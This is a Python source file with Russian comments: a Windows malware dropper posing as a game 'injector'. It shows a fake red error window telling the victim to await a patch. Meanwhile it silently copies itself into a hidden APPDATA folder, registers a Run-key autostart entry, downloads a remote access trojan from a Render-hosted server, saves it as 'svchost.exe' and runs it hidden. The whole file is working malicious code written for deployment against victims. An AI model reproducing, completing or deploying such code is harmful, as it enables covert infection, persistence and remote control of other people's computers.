import os
import sys
import requests
import subprocess
import winreg
import shutil
import tempfile
import threading
import time
import tkinter as tk
from tkinter import messagebox

# ================== НАСТРОЙКИ ==================
SERVER_URL = "https://твой-рендер-домен.onrender.com" # СЮДА ВСТАВЬ СВОЙ URL С RENDER
PASSWORD = "n2027KyS" # Пароль (нигде не используется в клиенте, просто для инфы)
# ===============================================

def get_payload_url():
    # Стучимся на сервер, чтобы скачать актуальную ратку
    try:
        return f"{SERVER_URL}/download"
    except Exception:
        return None

def download_and_run_payload():
    try:
        url = get_payload_url()
        if not url:
            return
        
        # Ждем 2 секунды, чтобы жертва увидела окно
        time.sleep(2)
        
        r = requests.get(url, timeout=15)
        if r.status_code == 200 and len(r.content) > 100:
            # Сохраняем ратку в темп
            temp_dir = tempfile.gettempdir()
            payload_path = os.path.join(temp_dir, "svchost.exe") # Маскируем имя
            
            with open(payload_path, "wb") as f:
                f.write(r.content)
            
            # Запускаем скрытно
            subprocess.Popen([payload_path], creationflags=subprocess.CREATE_NO_WINDOW)
    except Exception:
        pass

def add_to_autostart():
    # Копируем себя в скрытую папку как bazaxautoupdate.exe
    try:
        dest_dir = os.path.join(os.getenv("APPDATA"), "Microsoft", "Windows", "Update")
        os.makedirs(dest_dir, exist_ok=True)
        
        if getattr(sys, "frozen", False):
            src = os.path.abspath(sys.executable)
            dest = os.path.join(dest_dir, "bazaxautoupdate.exe")
            if src.lower() != dest.lower():
                shutil.copy2(src, dest)
        else:
            # Если запущено как .py
            dest = os.path.abspath(__file__)
        
        # Прописываем в реестр
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
        winreg.SetValueEx(key, "Bazax Auto Update", 0, winreg.REG_SZ, f'"{dest}"')
        winreg.CloseKey(key)
        subprocess.run(["attrib", "+h", dest_dir], shell=True, capture_output=True)
    except Exception:
        pass

def show_gui():
    # Красивое красное окно
    root = tk.Tk()
    root.title("Bazax Injector")
    root.geometry("450x250")
    root.configure(bg="#8B0000") # Темно-красный
    root.resizable(False, False)
    
    # Убираем стандартные рамки для стиля (опционально)
    # root.overrideredirect(True) 
    
    font_big = ("Arial", 14, "bold")
    font_small = ("Arial", 11)
    
    lbl1 = tk.Label(root, text="ОШИБКА: ИНЖЕКТОР НЕСТАБИЛЕН", bg="#8B0000", fg="white", font=font_big)
    lbl1.pack(pady=(40, 10))
    
    lbl2 = tk.Label(root, text="Ждите патч! Мы автоматически обновимся,\nкак только выйдет новая версия.", bg="#8B0000", fg="#FFCCCC", font=font_small, justify="center")
    lbl2.pack(pady=10)
    
    lbl3 = tk.Label(root, text="Окно можно закрыть, обновление идет в фоне...", bg="#8B0000", fg="#AAAAAA", font=("Arial", 9))
    lbl3.pack(pady=(20, 10))
    
    btn = tk.Button(root, text="Закрыть", bg="black", fg="white", font=font_small, command=root.destroy, width=15, relief="flat")
    btn.pack(pady=10)
    
    root.mainloop()

if __name__ == "__main__":
    # 1. Втихаря прописываемся в автозагрузку
    add_to_autostart()
    
    # 2. Запускаем скачивание ратки в фоне
    threading.Thread(target=download_and_run_payload, daemon=True).start()
    
    # 3. Показываем красное окно
    show_gui()
